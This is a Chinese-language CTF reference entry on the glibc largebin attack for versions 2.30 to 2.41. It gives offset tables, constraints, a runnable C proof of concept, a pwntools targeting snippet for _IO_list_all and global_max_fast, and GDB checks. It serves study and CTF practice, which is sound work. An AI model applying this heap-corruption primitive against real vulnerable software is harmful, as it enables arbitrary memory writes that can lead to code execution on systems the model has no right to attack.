---
id: glibc-largebin-attack
title: "glibc largebin attack：2.30+ 写堆地址到任意目标"
category: 02-Pwn
subcategory: heap
summary: "利用 largebin 插入缺少 nextsize 校验的小块分支，把 victim 堆地址写入任意可写地址。"
glibc_versions: [">=2.30", "<=2.41"]
arch: [amd64]
platform: [linux]
primitives: [uaf, arbitrary-write, heap-address-write]
provides: [arbitrary-write, heap-pointer-write]
mitigations_bypass: [full-relro]
reliability: medium
verified_on: []
tags: [glibc-2.35, glibc-2.39, largebin, largebin-attack, bk_nextsize, fd_nextsize, _IO_list_all, global_max_fast, full-relro, heap-pointer]
sources:
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/large_bin_attack.c"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/heap/ptmalloc2/large-bin-attack.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/libc-heap/heap-memory-functions/malloc-and-sysmalloc.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

**版本矩阵（x86_64，主 arena）**

| glibc | 插入分支/校验 | 可利用写入 | 备注 |
|---|---|---|---|
| 2.23–2.29 | 传统 largebin 插入无完整性检查 | `bk+0x10`、`bk_nextsize+0x20` 均可写 victim | 可同时打两个目标；2.30 起失效 |
| 2.30–2.41 | `size >= smallest` 路径检查 `fwd->bk_nextsize->fd_nextsize == fwd` 和 `bck->fd == fwd` | 仅 `size < smallest` 分支免检，写 `(p1->bk_nextsize)+0x20 = victim` | 本文件主线；how2heap 标注上界 `<2.42` |
| 2.42+ | how2heap 标注已有新补丁，需按目标 libc 重新核对 | 旧模板不保证可用 | 不要直接套用本文件偏移 |

**largebin 相关 chunk 字段（相对 chunk 头，x86_64）**

| 偏移 | 字段 | 攻击中的含义 |
|---|---|---|
| 0x00 | `prev_size` | 前向空闲块大小；插入不依赖 |
| 0x08 | `size` | 必须落在 largebin，`> 0x3f0` 的请求通常得到 `>=0x400` 的 chunk |
| 0x10 | `fd` | 插入序双向链表后继 |
| 0x18 | `bk` | 插入序双向链表前驱 |
| 0x20 | `fd_nextsize` | 按大小排序的链后继 |
| 0x28 | `bk_nextsize` | 按大小排序的链前驱；2.30+ 唯一可滥用的写入口 |

- 对用户指针 `p1`，`p1[0]` 是 chunk+0x10 的 `fd`，所以 `p1[3]` 正是 chunk+0x28 的 `bk_nextsize`。
- 关键若新 unsorted chunk 大小 **严格小于** 该 large bin 当前最小值，进入免检分支：
  `victim->bk_nextsize = fwd->fd->bk_nextsize; ... fwd->fd->bk_nextsize = victim->bk_nextsize->fd_nextsize = victim;`
  结果向 `(fwd->fd->bk_nextsize)+0x20` 写入 `victim`（堆地址）。
- 目标必须可写；写入值是 `victim` 的 **chunk 头地址**（不是用户指针），低 4 位通常为 `0x0`。
- 触发排序必须请求一个会消费 unsorted bin 的分配；不是任意 `malloc` 都会立即处理该块。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **先让 p1 进入 largebin**：`free(p1)` 先入 unsorted，再用一个大于 p1 的请求（如 `malloc(0x438)`）逼 `_int_malloc` 排序。p2 必须留在 unsorted，且 `chunksize(p2) < chunksize(p1)`，二者属于同一 large bin 索引。
2. **保护块隔离**：p1、p2 之间或后方放 0x18~0x20 的 guard chunk；否则 `free` 会与相邻空闲块或 top 合并，大小和布局同时失控。
3. **只敢改 p1 的 `bk_nextsize`**：p1 已在 largebin 后，通过 overflow/UAF 写入 `p1[3] = target - 0x20`。不要先免费/重新分配 p1，否则 largebin 的 unlink/nextsize 完整性检查会先 abort。
4. **让 p2 成为最小的新块**：p2 的 chunk size 必须严格小于 p1。若相等，插入走“第二个位置”分支，不触发写入；若更大，进入带两项检查的路径。
5. **面向 `_IO_list_all` 的布局约束**：写入的是 p2 的 chunk 头。若直接用 p2 冒充 `_IO_FILE*`，必须同时兼容被 largebin 改写的 `fd/bk/fd_nextsize/bk_nextsize`、`_flags`、`_mode`、`_wide_data`、vtable 等字段；很多题目会另放 fake FILE，或接受 `_flags=0` 的宽流路径。冲突时先换 victim，或先在目标附近取得更强写原语。
6. **面向 `global_max_fast` 的约束**：写入大堆指针会把该上限抬高，但 fastbin 索引/后续请求大小需要重新计算；它通常只是中间原语，不是直接 RCE。目标字之后若还要被 `malloc`/`free` 使用，至少要保证后续操作不会立即踩到被污染的 `bk_nextsize`。
7. **安全链接不覆盖此路径**：`fd/bk/fd_nextsize/bk_nextsize` 是裸指针，不是 tcache 的 `PREV_PTR` 编码；但若 p2 随后进入 tcache，另需按地址 `>>12` 编码。
8. **写完立即使用或修复**：victim 的 `bk_nextsize` 会保留 `target-0x20`；继续做 largebin 分配/摘除可能读它。若后续还要有 largebin 操作，先把链修回或让目标写直接导向终局（FSOP、改函数表指针、泄露等）。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

**C 直接复现（用目标 libc 的 loader 编译/运行）**

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

int main(void) {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    volatile uintptr_t target_word = 0;       /* 换成 libc+全局变量偏移 */
    size_t *p1 = malloc(0x428);               /* chunk size 0x430 */
    void   *g1 = malloc(0x18);
    size_t *p2 = malloc(0x418);               /* chunk size 0x420，必须更小 */
    void   *g2 = malloc(0x18);

    free(p1);
    void *sort1 = malloc(0x438);              /* 只排序 p1，保留 p2 在 unsorted */
    free(p2);

    p1[3] = (uintptr_t)((char *)&target_word - 0x20);  /* p1->bk_nextsize */
    void *sort2 = malloc(0x438);              /* 排序 p2，触发任意写 */

    printf("target=%p now=%p victim=%p\n",
           (void *)&target_word, (void *)target_word, (void *)(p2 - 2));
    return (target_word == (uintptr_t)(p2 - 2)) ? 0 : 1;
}
```

```bash
# 用准确版本验证：不要用宿主 libc 代替题目 libc
gcc -g -O0 large_bin_attack.c -Wl,--dynamic-linker=./ld-linux-x86-64.so.2 \
    -Wl,-rpath,. -L. -lc -o large_bin_attack
./large_bin_attack
```

**pwntools 中的目标计算与常见目标**

```python
from pwn import p64

target = libc.address + TARGET_OFF        # 必须来自精确 libc 的符号/逆向
write_payload = p64(target - 0x20)        # 写入 p1[3]；target 处随后得到 p2 的 chunk 头

# 例：_IO_list_all 是可写的全局指针；写入值将是 p2_chunk，而非任意值
IO_LIST_ALL = libc.sym["_IO_list_all"]
# 若要让 _IO_list_all 指向已布置在堆上的 fake FILE，需要让该 fake FILE 从 p2_chunk 开始
# 或先取得别的写原语；不能把 p2_chunk 当“任意指针”随意指定。
```

**GDB 核对点**

```gdb
set $p1 = (char *)p1_user - 0x10
x/6gx $p1
# 预期：+0x28 为 target-0x20，free 后 largebin 中只改这一项
x/gx target
b _int_malloc
# 在排序 p2 的分支观察 v->bk_nextsize->fd_nextsize = v
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 失败模式 | 症状 | 直接修法 |
|---|---|---|
| p1/p2 大小顺序反了 | `malloc(): largebin double linked list corrupted` 或目标仍为 0 | 让 p2 严格小于 p1，并确认 p1 已先排序；检查 p2 是否在 unsorted |
| tcache/相邻块干扰 | 请求被 tcache 接走、或 free 时与 guard/top 合并 | 该尺寸超出 tcache 上限（常见 0x410）；每块之间加 guard，禁用/绕开相邻合并 |
| 目标偏移写错 0x10 | 写到 `target-0x10` 或读到垃圾 | 记住写入点是 `bk_nextsize+0x20`，所以 p1[3] 应填 `target-0x20`，不是 `target-0x10` |
| 写完后继续用 largebin | 第二次分配/摘除时报 nextsize/double linked list corrupted | 写入完成立即转终局；或先恢复 p1 的 `bk_nextsize`/victim 链再操作 |
| 目标没有可写映射 | 运行时 SIGSEGV，`bk_nextsize->fd_nextsize` 写入失败 | 用 `vmmap`/`info proc mappings` 验证目标页；优先挑 libc 全局可写指针而不是只读表 |
